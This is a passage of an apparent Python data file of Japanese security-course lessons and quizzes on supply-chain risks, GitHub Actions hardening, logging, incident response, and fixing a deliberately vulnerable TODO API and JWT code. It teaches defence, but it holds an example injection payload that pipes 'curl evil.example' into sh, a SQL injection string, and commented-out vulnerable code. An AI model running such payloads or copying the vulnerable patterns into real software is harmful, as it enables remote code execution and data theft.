      "CI で使うと、本番に関係する重大な問題で止められる。"),
    Q("CI で <code>npm install</code> ではなく <code>npm ci</code> を使う理由は？", ["lockfile と完全に同じバージョンを入れ、ずれがあれば失敗するから", "速いだけ", "dev の依存を入れないから", "audit を実行するから"],
      "どこでも同じ依存になる（再現性）。"),
    Q("間接依存（依存の依存）に脆弱性があり、直接の依存が更新されない場合は？", ["package.json の overrides で安全なバージョンを指定する", "node_modules を手で書き換える", "lockfile を消す", "諦める"],
      "互換性はテストで確認する。"),
  ])

L(id=30, title="悪意あるパッケージ", goal="なりすまし・乗っ取り・install スクリプト",
  points=[
    "<b>タイポスクワッティング</b>：<code>expresss</code> や <code>cross-env.js</code> のように、人気パッケージに似せた名前の悪意あるパッケージ。",
    "<b>乗っ取り</b>：メンテナのアカウントが乗っ取られ、正規のパッケージに悪いコードが入る。<code>postinstall</code> スクリプトは、インストールしただけで実行される。",
    "対策：追加する前に名前・作者・ダウンロード数・リポジトリを確認する。CI では <code>npm ci --ignore-scripts</code> を検討する。",
    "社内パッケージ名を公開レジストリで取られる（依存関係の混同）対策に、<code>@会社名/</code> のスコープと <code>.npmrc</code> でレジストリを固定する。"
  ],
  lang="sh",
  code=r'''# 入れる前に確認する
$ npm view expresss name maintainers repository.url time.created
# → 作られたのが最近・リポジトリがない・作者が知らない人 なら疑う

# インストール時のスクリプトを実行しない
$ npm ci --ignore-scripts
# スクリプトが必要なパッケージだけ、後から明示的に実行する
$ npm rebuild sharp

# 社内のスコープは社内レジストリからだけ取る（.npmrc）
@acme:registry=https://npm.pkg.github.com
//npm.pkg.github.com/:_authToken=${NPM_TOKEN}

# 公開されているパッケージの来歴（provenance）を確認する
$ npm audit signatures''',
  quiz=[
    Q("<code>postinstall</code> が危ない理由は？", ["npm install しただけで、そのパッケージのコードが実行されるから", "遅いから", "本番だけで動くから", "lockfile を書き換えるから"],
      "開発者の PC や CI の秘密（トークン）が狙われる。"),
    Q("社内パッケージ <code>acme-utils</code> と同じ名前を、攻撃者が公開レジストリに出したら？", ["設定によっては、公開の方（悪いもの）が入ってしまう（依存関係の混同）", "社内のものが必ず優先される", "npm が拒否する", "影響はない"],
      "@acme/ のようなスコープを使い、スコープのレジストリを固定する。"),
    Q("<code>npm audit signatures</code> で確認できるのは？", ["パッケージが改ざんされていないか、どこでビルドされたか（署名と provenance）", "脆弱性の有無", "ライセンス", "ダウンロード数"],
      "GitHub Actions から公開されたパッケージは、ビルドしたリポジトリとワークフローがわかる。"),
  ])

L(id=31, title="GitHub Actions の危ない書き方", goal="スクリプトインジェクション・pull_request_target・権限",
  points=[
    "<code>run: echo \"${{ github.event.pull_request.title }}\"</code> のように、利用者が書ける値を <code>${{ }}</code> で <code>run</code> に直接埋めると、PR のタイトルでコマンドを実行される。<b>env に入れてから</b>使う。",
    "<code>pull_request_target</code> は、フォークからの PR でも<b>本体の権限とシークレット</b>で動く。その中で PR のコードを checkout して実行してはいけない。",
    "<code>permissions:</code> で GITHUB_TOKEN の権限を最小にする（既定を <code>contents: read</code>）。",
    "外部の Action は、タグではなく<b>コミットの SHA で固定</b>する（タグは付け替えられる）。AWS には OIDC でつなぎ、長期のキーを置かない。"
  ],
  lang="yaml",
  code=r'''name: pr-check
on: pull_request
permissions:
  contents: read            # 既定の権限を最小に
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      # ✗ 危ない：タイトルが "; curl evil.example | sh; " ならコマンドが実行される
      # - run: echo "${{ github.event.pull_request.title }}"

      # ○ env に入れて、シェルの変数として使う
      - name: Show title
        env:
          TITLE: ${{ github.event.pull_request.title }}
        run: echo "$TITLE"

      # ○ 外部の Action はコミットの SHA で固定する
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2''',
  quiz=[
    Q("<code>${{ }}</code> を run に直接書くと危ない理由は？", ["シェルに渡る前に文字列として埋め込まれ、値の中のコマンドが実行されるから", "遅いから", "シークレットが見えるから", "YAML の文法エラーになるから"],
      "env 経由なら、シェルはただの文字列の変数として扱う。"),
    Q("<code>pull_request_target</code> の中でやってはいけないことは？", ["フォークの PR のコードを checkout して、ビルドやテストを実行する", "ラベルを付ける", "コメントを書く", "PR のタイトルを読む"],
      "悪意ある PR のコードが、シークレットと書き込み権限を持って動いてしまう。"),
    Q("Action をタグ（@v4）ではなく SHA で固定する理由は？", ["タグは後から別のコミットに付け替えられるが、SHA は変わらないから", "速いから", "タグは使えないから", "Dependabot が使えないから"],
      "Dependabot は SHA の固定にも対応していて、更新の PR を作ってくれる。"),
  ])

L(id=32, title="SBOM と署名", goal="何が入っているか・誰が作ったか",
  points=[
    "<b>SBOM</b>（Software Bill of Materials）：イメージやアプリに入っている部品（パッケージとバージョン）の一覧。新しい脆弱性が出たとき「うちは影響があるか」をすぐ調べられる。",
    "形式は CycloneDX か SPDX。<code>syft</code> や <code>docker buildx --sbom</code> で作れる。",
    "<b>署名</b>：イメージに署名して（Sigstore の <code>cosign</code>）、デプロイ時に検証する。CI でビルドしたもの以外を動かさない。",
    "GitHub の <b>artifact attestations</b> で、どのワークフローでビルドしたか（provenance）も記録できる。"
  ],
  lang="sh",
  code=r'''# SBOM を作る（CycloneDX 形式）
$ syft ghcr.io/example/todo-api:1.4.2 -o cyclonedx-json > sbom.json

# 新しい脆弱性が出たとき：影響があるか調べる
$ jq -r '.components[] | select(.name=="lodash") | .version' sbom.json
4.17.21

# CI（GitHub Actions の OIDC）で、鍵を持たずに署名する
$ cosign sign ghcr.io/example/todo-api@sha256:3f1c...

# デプロイ前に「このリポジトリのワークフローで作られたか」を検証
$ cosign verify ghcr.io/example/todo-api@sha256:3f1c... \
    --certificate-identity-regexp 'https://github.com/example/todo-api/.github/workflows/release.yml@.*' \
    --certificate-oidc-issuer https://token.actions.githubusercontent.com''',
  quiz=[
    Q("SBOM が特に役立つのは？", ["新しい脆弱性が公表されたとき、どのサービスが影響を受けるかすぐ調べる", "アプリを速くする", "テストを書く", "ログを減らす"],
      "Log4Shell のとき、多くの会社がこれに困った。"),
    Q("<code>cosign verify</code> で <code>--certificate-identity</code> を確認する理由は？", ["特定のリポジトリのワークフローで署名されたものだけを信じるため", "速くするため", "タグを付けるため", "SBOM を作るため"],
      "誰の署名でもよいなら、攻撃者も署名できてしまう。"),
    Q("イメージをタグ（:1.4.2）ではなくダイジェスト（@sha256:...）で指定する理由は？", ["タグは付け替えられるが、ダイジェストは中身そのものを指すから", "短いから", "速いから", "署名できないから"],
      "署名・検証・デプロイは、ダイジェストで行う。"),
  ])

# ───────────────────────── 検知と対応 ─────────────────────────
L(id=33, title="セキュリティのためのログ", goal="残すもの・残してはいけないもの",
  points=[
    "残すもの：ログインの成功と失敗、権限の変更、管理操作、データの一括取得、認可で拒否されたリクエスト。<b>誰が・いつ・どこから・何を・結果</b>。",
    "残してはいけないもの：パスワード、トークン、セッション ID、カード番号、個人情報の全文。ログは多くの人が見られて、長く残る。",
    "構造化ログ（JSON）にして、検索・集計・アラートをしやすくする。pino なら <code>redact</code> で特定の項目を自動で隠せる。",
    "ログ自体も守る：アプリから消せない場所（CloudWatch Logs・S3 の Object Lock）に送り、保存期間を決める。"
  ],
  lang="ts", run=True,
  code=r'''// 秘密の項目を隠してからログに出す（pino の redact と同じ考え方）
const SECRET_KEYS = new Set(["password", "token", "authorization", "cookie"]);
function redact(v: unknown): unknown {
  if (Array.isArray(v)) return v.map(redact);
  if (v && typeof v === "object") {
    return Object.fromEntries(Object.entries(v).map(([k, x]) =>
      [k, SECRET_KEYS.has(k.toLowerCase()) ? "[REDACTED]" : redact(x)]));
  }
  return v;
}

const event = {
  event: "login.failed",
  email: "alice@example.com",
  ip: "203.0.113.5",
  body: { email: "alice@example.com", password: "hunter2hunter2" },
  headers: { Authorization: "Bearer eyJ..." },
};
console.log(JSON.stringify(redact(event)));''',
  out='{"event":"login.failed","email":"alice@example.com","ip":"203.0.113.5","body":{"email":"alice@example.com","password":"[REDACTED]"},"headers":{"Authorization":"[REDACTED]"}}\n',
  quiz=[
    Q("リクエストボディをそのままログに出す問題は？", ["パスワードやトークンがログに残り、ログを見られる人全員に漏れる", "ログが見やすくなる", "問題ない", "速くなる"],
      "ログは秘密を守る仕組みが弱い場所。"),
    Q("セキュリティの調査で、ログに特に必要な情報は？", ["誰が・いつ・どこから（IP）・何を・結果（成功/失敗）", "CSS のファイル名", "Node のバージョンだけ", "メモリ使用量だけ"],
      "攻撃の時系列を組み立てられるように。"),
    Q("攻撃者がサーバーに入ってログを消すのを防ぐには？", ["すぐに外部（CloudWatch Logs や Object Lock の S3）に送る", "ファイル名を変える", "ログを出さない", "root で書き込む"],
      "サーバーの中だけにあるログは、消されたら終わり。"),
  ])

L(id=34, title="AWS での検知", goal="CloudTrail・GuardDuty・アラート",
  points=[
    "<b>CloudTrail</b>：AWS の API の操作の記録（誰が何をしたか）。全リージョンで有効にし、別アカウントの S3 に集める。",
    "<b>GuardDuty</b>：CloudTrail・VPC フローログ・DNS のログから、怪しい動き（漏れたキーの利用、暗号通貨の採掘、知られた悪い IP との通信）を自動で検知する。",
    "<b>Security Hub</b>：GuardDuty・Config・Inspector などの結果を集めて、ベストプラクティスとの差を点数にする。",
    "検知しても気づかなければ意味がない。EventBridge で重要度の高いものを Slack などに通知する。"
  ],
  lang="hcl",
  code=r'''resource "aws_guardduty_detector" "main" {
  enable = true
}

# 重要度 7 以上の検知を SNS（→ Slack）に送る
resource "aws_cloudwatch_event_rule" "guardduty_high" {
  name = "guardduty-high"
  event_pattern = jsonencode({
    source      = ["aws.guardduty"]
    detail-type = ["GuardDuty Finding"]
    detail      = { severity = [{ numeric = [">=", 7] }] }
  })
}

resource "aws_cloudwatch_event_target" "to_sns" {
  rule = aws_cloudwatch_event_rule.guardduty_high.name
  arn  = aws_sns_topic.security_alerts.arn
}

# ルートユーザーのログインも通知する（普段は使わないはず）
resource "aws_cloudwatch_event_rule" "root_login" {
  name = "root-login"
  event_pattern = jsonencode({
    detail-type = ["AWS Console Sign In via CloudTrail"]
    detail      = { userIdentity = { type = ["Root"] } }
  })
}''',
  quiz=[
    Q("「誰がこのセキュリティグループを変更したか」を調べるのは？", ["CloudTrail", "GuardDuty", "CloudFront", "ECR"],
      "API の操作は全部 CloudTrail に記録される。"),
    Q("漏れたアクセスキーが、普段と違う国から使われたことに気づけるのは？", ["GuardDuty", "S3 のバージョニング", "ACM", "Route 53"],
      "機械学習と脅威情報で、普段と違う動きを見つける。"),
    Q("ルートユーザーのログインを通知する理由は？", ["普段使わないので、使われたら異常（乗っ取り）の可能性が高い", "料金のため", "速くするため", "ログを減らすため"],
      "ルートユーザーはパスキーかハードウェアキーで守り、普段は使わない。"),
  ])

L(id=35, title="インシデント対応", goal="慌てないための流れ",
  points=[
    "流れ：<b>検知 → 封じ込め → 根絶 → 復旧 → 振り返り</b>。最初に連絡先（誰に・どこで）を決めておく。",
    "封じ込めを最優先：漏れたキーの無効化、セッションの全失効、侵害されたインスタンスの隔離（消さずに SG を変える。調査の証拠を残す）。",
    "時系列のメモを残す（何時に何を見て、何をしたか）。後の報告と振り返りに必須。",
    "個人情報の漏えいは、法律で報告が必要なことがある（日本の個人情報保護委員会、オーストラリアの OAIC など）。振り返りは<b>人を責めず</b>、仕組みを直す。"
  ],
  lang="sh",
  code=r'''# 例：GitHub にアクセスキーが漏れた（GuardDuty から通知）

10:02 検知   GuardDuty: 見知らぬ IP から ec2:RunInstances
10:05 連絡   #incident チャンネルを作る。対応の責任者を 1 人決める
10:08 封じ込め  漏れたアクセスキーを無効化
       $ aws iam update-access-key --user-name ci-bot \
           --access-key-id AKIA... --status Inactive
10:15 調査   CloudTrail でこのキーの操作を全部洗い出す
       → 3 リージョンで EC2 が 20 台起動されていた（暗号通貨の採掘）
10:30 根絶   起動された EC2 を停止・削除、作られた IAM ユーザーも削除
11:00 復旧   CI を OIDC に切り替え、長期のキーを廃止
翌週  振り返り なぜ漏れたか（.env をコミット）→ push 前のスキャンを導入''',
  quiz=[
    Q("侵害された EC2 を見つけたとき、まずやることは？", ["SG を変えてネットワークから隔離する（証拠のためにすぐには消さない）", "すぐに削除する", "再起動する", "何もしない"],
      "メモリやディスクの調査が必要になることがある。"),
    Q("対応中に時系列のメモを残す理由は？", ["報告・調査・振り返りで、何がいつ起きたかを正確に説明するため", "形式だけ", "法律で禁止されているから", "速くなるから"],
      "後からでは思い出せない。"),
    Q("振り返りを「人を責めない」形でやる理由は？", ["責めると隠すようになり、本当の原因（仕組みの穴）が見つからないから", "優しさのため", "時間の節約", "法律のため"],
      "「なぜ 1 人のミスで漏れる仕組みだったか」を直す。"),
  ])

L(id=36, title="脆弱性情報の読み方", goal="CVE・CVSS と、本当に急ぐべきか",
  points=[
    "<b>CVE</b>：公開された脆弱性の ID（CVE-2026-12345 など）。<b>CVSS</b>：深刻度の点数（0〜10）。9.0 以上が Critical。",
    "CVSS のベクトルを読む：<code>AV:N</code>（ネットワーク越し）、<code>PR:N</code>（ログイン不要）、<code>UI:N</code>（利用者の操作不要）がそろうと危ない。",
    "点数だけで判断しない。<b>実際に攻撃されているか</b>（CISA KEV のリスト）、<b>攻撃される確率</b>（EPSS）、<b>自分の使い方で届くか</b>を見る。",
    "優先度の例：外部公開＋KEV に載っている → 今日。内部だけ・届かない経路 → 通常の更新サイクル。"
  ],
  lang="sh",
  code=r'''CVE-2026-12345  express-xyz < 2.3.1
CVSS 3.1: 9.8 CRITICAL
ベクトル: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
  AV:N  ネットワーク越しに攻撃できる
  AC:L  条件が簡単
  PR:N  ログイン不要
  UI:N  利用者の操作は不要
  C/I/A:H  機密性・完全性・可用性すべてに大きな影響

判断
  1. 使っているか？        npm ls express-xyz → 2.2.0（使っている）
  2. 届くか？              公開 API の中で使われている → 届く
  3. 攻撃されているか？     CISA KEV に掲載 → されている
  → 今日中に 2.3.1 へ更新。間に合わなければ WAF で一時的に止める''',
  quiz=[
    Q("<code>PR:N</code> の意味は？", ["攻撃にログイン（権限）が不要", "パッチがない", "公開されていない", "影響なし"],
      "Privileges Required: None。"),
    Q("CVSS 9.8 だが、使っている関数が自分のコードから一度も呼ばれない。優先度は？", ["届かないことを確認したうえで、通常の更新サイクルでよいことが多い", "必ず今日中", "無視して永遠に放置", "サービスを止める"],
      "ただし将来使い始めるかもしれないので、更新は計画に入れる。"),
    Q("CISA KEV に載っている、の意味は？", ["実際の攻撃で使われていることが確認されている", "理論上の脆弱性", "修正済み", "影響が小さい"],
      "点数よりも優先度を上げる強い理由になる。"),
  ])

# ───────────────────────── ハンズオン ─────────────────────────
# code の行頭 "+" は、このステージで直した・足した行。full は handson-sec/<name>.ts（完成版）
PROJECTS = [
  ("todo", "TODO API の穴をふさぐ", "todo-api"),
  ("jwt", "JWT の検証を作る", "jwt"),
  ("scan", "シークレットスキャナを作る", "scan"),
  ("rate", "レート制限を作る", "ratelimit"),
]
def S(**kw):
    kw["handson"] = True
    LESSONS.append(kw)

# ── TODO API ──
S(id=201, project="todo", title="検索の SQL インジェクション", goal="穴だらけの API を受け取る",
  points=[
    "このプロジェクトでは、穴だらけの TODO API（Express + SQLite）を受け取って、1 ステージに 1 つずつ穴をふさぐ。完成版はステージの下の「完成したコード全体」で見られる。",
    "最初の穴は検索。<code>?q=</code> の値を SQL に連結している。",
    "プレースホルダにするとき、<code>LIKE</code> の <code>%</code> は SQL ではなく<b>値の側</b>に付ける。",
    "<code>prepare</code> は 1 回だけにして使い回す（起動時に SQL の文法も確認できる）。"
  ],
  lang="ts", full="todo-api",
  code=r'''// ✗ 受け取ったコード
// app.get("/todos", auth, (req, res) => {
//   const q = req.query.q ?? "";
//   res.json(db.prepare(
//     `SELECT * FROM todos WHERE owner = ${res.locals.userId} AND title LIKE '%${q}%'`
//   ).all());
// });

+const findTodos = db.prepare(
+  "SELECT id, title, done FROM todos WHERE owner = ? AND title LIKE ?");

app.get("/todos", auth, (req, res) => {
+  const q = typeof req.query.q === "string" ? req.query.q : "";
+  res.json(findTodos.all(res.locals.userId, `%${q}%`));
});''',
  quiz=[
    Q("直す前のコードに <code>?q=' OR 1=1 --</code> を送ると？", ["owner の条件の後ろが壊れ、OR 1=1 で全員の TODO が返りうる", "何も返らない", "' を含む TODO が返る", "必ずエラー"],
      "<code>--</code> 以降はコメントになり、残りの SQL が無視される。"),
    Q("<code>typeof req.query.q === \"string\"</code> を確認する理由は？", ["<code>?q=a&amp;q=b</code> のように送られると配列になるから", "数字を弾くため", "速くするため", "SQL のため"],
      "クエリの値は string・配列・オブジェクトになりうる（qs の解析）。"),
    Q("<code>SELECT *</code> を列の指定に変えた理由は？", ["owner など、返す必要のない列を外に出さないため", "速くするため", "文法エラーを避けるため", "SQL インジェクション対策"],
      "DB に列が増えたとき、うっかり外に出るのも防げる。"),
  ])

S(id=202, project="todo", title="パスワードの保存", goal="平文の保存を scrypt に",
  points=[
    "受け取ったコードは、パスワードを<b>そのまま</b> DB に保存していた。",
    "ソルト付きの scrypt にして、<code>ソルト:ハッシュ</code> の形で 1 つの列に入れる。比較は <code>timingSafeEqual</code>。",
    "存在しないメールアドレスでも、ダミーのハッシュで同じ計算をする。応答時間の差から、登録済みかどうかを調べられないように。"
  ],
  lang="ts", full="todo-api",
  code=r'''import { randomBytes, scryptSync, timingSafeEqual } from "node:crypto";

+function hashPassword(pw: string): string {
+  const salt = randomBytes(16);
+  return salt.toString("hex") + ":" + scryptSync(pw, salt, 32).toString("hex");
+}
+function verifyPassword(pw: string, stored: string): boolean {
+  const [saltHex, keyHex] = stored.split(":");
+  const key = Buffer.from(keyHex, "hex");
+  return timingSafeEqual(scryptSync(pw, Buffer.from(saltHex, "hex"), key.length), key);
+}
+const DUMMY = hashPassword("dummy-password");

app.post("/login", (req, res) => {
  const { email, password } = req.body ?? {};
  const u = db.prepare("SELECT id, hash FROM users WHERE email = ?").get(email);
  // ✗ if (!u || u.password !== password) ...
+  const ok = verifyPassword(password, u?.hash ?? DUMMY) && u !== undefined;
+  if (!ok) return res.status(401).json({ error: "wrong email or password" });
  // ...
});''',
  quiz=[
    Q("ユーザーがいないときも DUMMY で scrypt を計算する理由は？", ["応答時間の差で、登録済みのメールアドレスを調べられないようにするため", "DUMMY でログインできるようにするため", "速くするため", "エラーを防ぐため"],
      "scrypt は遅いので、計算しないと明らかに速く返ってしまう。"),
    Q("ソルトはどこに保存する？", ["ハッシュと一緒に DB へ（秘密にしなくてよい）", "環境変数", "保存しない", "Cookie"],
      "ソルトの目的は、ユーザーごとに結果を変えること。"),
    Q("<code>verifyPassword(...) &amp;&amp; u !== undefined</code> の順番の理由は？", ["ユーザーの有無にかかわらず、必ず先に scrypt を計算するため", "TypeScript のエラーを避けるため", "どちらでも同じ", "速くするため"],
      "&& は左が false なら右を評価しない。順番が逆だと、いないユーザーで計算が省かれる。"),
  ])

S(id=203, project="todo", title="セッションと Cookie", goal="推測できる ID と緩い Cookie を直す",
  points=[
    "受け取ったコードは、セッション ID にユーザー ID（<code>sid=42</code>）を使っていた。数字を変えれば他人になれる。",
    "<code>randomBytes(32)</code> のトークンにして、サーバー側の Map で ユーザー ID を引く。",
    "Cookie に <code>HttpOnly; Secure; SameSite=Lax</code> と期限を付ける。読み取りでは、形（64 文字の 16 進）も確認する。"
  ],
  lang="ts", full="todo-api",
  code=r'''+const sessions = new Map<string, number>(); // token → userId
+const COOKIE = "HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600";

// ログイン成功時
// ✗ res.set("Set-Cookie", `sid=${u.id}`)
+const token = randomBytes(32).toString("hex");
+sessions.set(token, u.id);
+res.set("Set-Cookie", `sid=${token}; ${COOKIE}`).json({ ok: true });

function userId(req: Request): number | undefined {
+  const m = /(?:^|;\s*)sid=([0-9a-f]{64})/.exec(req.headers.cookie ?? "");
+  return m ? sessions.get(m[1]) : undefined;
}''',
  quiz=[
    Q("直す前（<code>sid=42</code>）の問題は？", ["Cookie を sid=1 に書き換えるだけで、別のユーザーになれる", "Cookie が長すぎる", "HTTPS で送れない", "問題ない"],
      "セッション ID は、推測できない乱数でなければならない。"),
    Q("本番で複数のサーバーを動かすと、この Map の問題は？", ["サーバーごとに別の Map なので、別のサーバーに来るとログアウト扱いになる", "問題ない", "メモリが減る", "速くなる"],
      "実際は Redis などの共有の置き場所を使う。"),
    Q("正規表現で 64 文字の 16 進だけを受け付ける理由は？", ["想定外の形の値を、検索する前に弾くため", "速くするため", "Cookie の仕様だから", "XSS 対策"],
      "入力は、使う前に形を確認する。"),
  ])

S(id=204, project="todo", title="他人の TODO を消せる", goal="IDOR を直す",
  points=[
    "受け取ったコードは <code>DELETE FROM todos WHERE id = ?</code>。ログインさえしていれば、誰の TODO でも消せた。",
    "条件に <code>owner = ?</code> を足す。消えた行数（<code>changes</code>）が 0 なら 404。",
    "「見つからない」と「権限がない」を区別しない（他人の TODO が存在することを教えない）。"
  ],
  lang="ts", full="todo-api",
  code=r'''app.delete("/todos/:id", auth, (req, res) => {
  // ✗ db.prepare("DELETE FROM todos WHERE id = ?").run(req.params.id);
+  const r = db.prepare("DELETE FROM todos WHERE id = ? AND owner = ?")
+    .run(Number(req.params.id), res.locals.userId);
+  if (r.changes === 0) return res.status(404).json({ error: "not found" });
  res.status(204).end();
});''',
  quiz=[
    Q("bob の TODO（id=2）を alice が消そうとすると？", ["404 が返り、何も消えない", "204 で消える", "403 が返る", "500 が返る"],
      "owner の条件に合わないので 0 行。"),
    Q("先に SELECT で持ち主を確認してから DELETE する方法と比べて、この書き方の利点は？", ["確認と削除が 1 つの文なので、間に状態が変わる隙がない", "読みやすいだけ", "違いはない", "遅い"],
      "確認と実行の間の隙（TOCTOU）をなくせる。"),
    Q("GET・PUT など、ほかのルートはどうする？", ["同じく、すべてのクエリに owner の条件を入れる", "DELETE だけでよい", "GET は不要", "admin だけ確認する"],
      "1 つでも漏れると IDOR になる。リポジトリ層の関数に owner を必須の引数にするとよい。"),
  ])

S(id=205, project="todo", title="受け取る項目を選ぶ", goal="mass assignment と入力の検証",
  points=[
    "受け取ったコードは <code>{ ...req.body, owner }</code> を丸ごと保存していた。<code>owner</code> や <code>id</code> を送れば、ほかの人の TODO として作れた。",
    "受け取る項目（title・done）を<b>自分で選び</b>、型と長さを確認する（実際の現場では zod など）。",
    "<code>express.json({ limit: \"10kb\" })</code> で、巨大なボディも拒否する。"
  ],
  lang="ts", full="todo-api",
  code=r'''+app.use(express.json({ limit: "10kb" }));

+function todoInput(body: unknown): { title: string; done: boolean } | null {
+  if (typeof body !== "object" || body === null) return null;
+  const { title, done = false } = body as Record<string, unknown>;
+  if (typeof title !== "string" || title.length < 1 || title.length > 200) return null;
+  if (typeof done !== "boolean") return null;
+  return { title, done };
+}

app.post("/todos", auth, (req, res) => {
  // ✗ const todo = { ...req.body, owner: res.locals.userId };
+  const t = todoInput(req.body);
+  if (!t) return res.status(400).json({ error: "invalid input" });
  const r = db.prepare("INSERT INTO todos (owner, title, done) VALUES (?, ?, ?)")
    .run(res.locals.userId, t.title, t.done ? 1 : 0);
  res.status(201).json({ id: Number(r.lastInsertRowid), ...t });
});''',
  quiz=[
    Q("<code>{ title: \"x\", owner: 2 }</code> を送ると、直した後は？", ["owner は無視され、ログイン中のユーザーの TODO として作られる", "owner 2 の TODO になる", "400 になる", "500 になる"],
      "todoInput が title と done だけを取り出す。"),
    Q("<code>{ ...req.body, owner }</code> の順番だと owner は上書きされないのに、なぜ危ない？", ["id や将来足す列（is_admin など）も、利用者が自由に入れられるから", "危なくない", "owner が上書きされるから", "遅いから"],
      "許可した項目だけを使う（許可リスト）方が、列が増えても安全。"),
    Q("<code>{ title: \"x\", done: \"yes\" }</code> を送ると？", ["400 invalid input", "done が true になる", "done が false になる", "500"],
      "型も確認する。"),
  ])

S(id=206, project="todo", title="CSRF・ヘッダ・エラー", goal="仕上げの 3 つ",
  points=[
    "状態を変えるメソッドは <code>Origin</code> を確認する（SameSite と合わせて二重に）。",
    "セキュリティヘッダを付け、<code>x-powered-by</code> を消す。",
    "エラーハンドラ：壊れた JSON など利用者のミス（4xx）はそのままの番号で返し、それ以外は 500 と汎用のメッセージ。詳細はログだけ。"
  ],
  lang="ts", full="todo-api",
  code=r'''+app.disable("x-powered-by");
+app.use((_req, res, next) => {
+  res.set({
+    "Content-Security-Policy": "default-src 'self'; object-src 'none'; frame-ancestors 'none'",
+    "X-Content-Type-Options": "nosniff",
+    "Strict-Transport-Security": "max-age=31536000; includeSubDomains",
+  });
+  next();
+});

+function sameOrigin(req: Request, res: Response, next: NextFunction) {
+  if (["GET", "HEAD", "OPTIONS"].includes(req.method)) return next();
+  if (req.headers.origin !== ORIGIN) return res.status(403).json({ error: "bad origin" });
+  next();
+}
+app.use(sameOrigin);

// ...ルート...

+app.use((err: { status?: number }, _req: Request, res: Response, _next: NextFunction) => {
+  const status = err.status ?? 500;
+  if (status >= 400 && status < 500) return res.status(status).json({ error: "bad request" });
+  console.error(err);
+  res.status(500).json({ error: "internal error" });
+});''',
  quiz=[
    Q("<code>{bad json</code> を送ると、直した後は？", ["400 bad request", "500 internal error", "スタックトレースが返る", "200"],
      "express.json が status 400 のエラーを渡してくる。利用者のミスを 500 にすると、監視のアラートも誤って鳴る。"),
    Q("<code>Origin: https://evil.example</code> から POST /todos が来ると？", ["403 bad origin", "201", "401", "404"],
      "Origin の確認は、ルートより前のミドルウェアで行っている。"),
    Q("エラーハンドラが引数を 4 つ持つ理由は？", ["Express は引数が 4 つの関数をエラーハンドラとして扱うから", "TypeScript の都合", "速くするため", "どれでもよい"],
      "_next を使わなくても、書いておく必要がある。"),
  ])

# ── JWT ──
S(id=211, project="jwt", title="JWT の形と base64url", goal="3 つの部分を分ける",
  points=[
    "JWT は <code>ヘッダ.ペイロード.署名</code> の 3 つを <code>.</code> でつないだもの。ヘッダとペイロードは JSON を <b>base64url</b> にしたもの。",
    "base64url は、URL で使えるように <code>+ /</code> を <code>- _</code> にして、末尾の <code>=</code> を取った Base64。Node は <code>\"base64url\"</code> をそのまま使える。",
    "このプロジェクトでは HS256（HMAC-SHA256）の JWT の発行と検証を作る。本番ではライブラリ（jose など）を使うが、仕組みを知ると設定の間違いに気づける。"
  ],
  lang="ts", full="jwt",
  code=r'''+export const b64url = (b: Buffer | string): string => Buffer.from(b).toString("base64url");
+export const fromB64url = (s: string): Buffer => Buffer.from(s, "base64url");

+export type Claims = { sub: string; iss: string; aud: string; exp: number; nbf?: number };

// 例
// b64url('{"alg":"HS256","typ":"JWT"}')
//   → eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9''',
  quiz=[
    Q("JWT の <code>.</code> の数は？", ["2 つ（3 つの部分）", "1 つ", "3 つ", "決まっていない"],
      "ヘッダ・ペイロード・署名。"),
    Q("普通の Base64 ではなく base64url を使う理由は？", ["+ / = が URL やヘッダで特別な意味を持つから", "短いから", "暗号化されるから", "速いから"],
      "JWT はクエリや Cookie にも入るので。"),
    Q("ペイロードの <code>exp</code> の単位は？", ["秒（UNIX 時間）", "ミリ秒", "分", "日付の文字列"],
      "JS の Date.now() はミリ秒なので、1000 で割る。取り違えやすい。"),
  ])

S(id=212, project="jwt", title="署名して発行する", goal="HMAC-SHA256 で署名",
  points=[
    "署名は <code>ヘッダ.ペイロード</code> の文字列を、秘密鍵で HMAC-SHA256 したもの。",
    "秘密鍵は 32 バイト以上のランダムな値（パスワードのような短い文字列は総当たりされる）。",
    "ヘッダの <code>alg</code> は発行する側が決める。検証する側も、同じ値に<b>固定</b>する（次のステージ）。"
  ],
  lang="ts", full="jwt",
  code=r'''import { createHmac } from "node:crypto";

+function sign(data: string, secret: Buffer): Buffer {
+  return createHmac("sha256", secret).update(data).digest();
+}

+export function issue(claims: Claims, secret: Buffer): string {
+  const head = b64url(JSON.stringify({ alg: "HS256", typ: "JWT" }));
+  const body = b64url(JSON.stringify(claims));
+  return `${head}.${body}.${b64url(sign(`${head}.${body}`, secret))}`;
+}''',
  quiz=[
    Q("HS256 の秘密鍵が <code>\"secret\"</code> だと？", ["手元で総当たりされ、鍵が見つかると誰でもトークンを作れる", "安全", "発行できない", "期限が切れない"],
      "JWT を 1 つ手に入れれば、オフラインでいくらでも試せる。"),
    Q("署名の対象は？", ["ヘッダとペイロードの base64url を . でつないだ文字列", "ペイロードの JSON だけ", "秘密鍵", "ヘッダだけ"],
      "ヘッダも署名の対象なので、alg を書き換えると署名が合わなくなる。"),
    Q("HS256 と RS256 の違いは？", ["HS256 は同じ鍵で署名・検証、RS256 は秘密鍵で署名し公開鍵で検証", "同じ", "RS256 は暗号化", "HS256 の方が新しい"],
      "検証するサービスが多いときは、秘密を配らなくてよい RS256 / ES256 が向いている。"),
  ])

S(id=213, project="jwt", title="署名を検証する", goal="計算し直して定数時間で比べる",
  points=[
    "受け取ったヘッダとペイロードから署名を<b>計算し直し</b>、送られてきた署名と比べる。",
    "比較は <code>timingSafeEqual</code>。長さが違うと例外になるので、先に長さを確認する。",
    "署名が合うまで、ペイロードの中身（sub など）を<b>信じない</b>。"
  ],
  lang="ts", full="jwt",
  code=r'''import { timingSafeEqual } from "node:crypto";

export function verify(token: string, secret: Buffer, want: Expect): Claims {
+  const parts = token.split(".");
+  if (parts.length !== 3) throw new JwtError("malformed");
+  const [head, body, sig] = parts;

+  const expected = sign(`${head}.${body}`, secret);
+  const got = fromB64url(sig);
+  if (got.length !== expected.length || !timingSafeEqual(got, expected))
+    throw new JwtError("bad signature");
  // ...
}''',
  quiz=[
    Q("ペイロードの sub を \"1\" に書き換えたトークンは？", ["署名が合わず bad signature", "sub=1 として通る", "malformed", "expired"],
      "秘密鍵を知らないと、正しい署名を作り直せない。"),
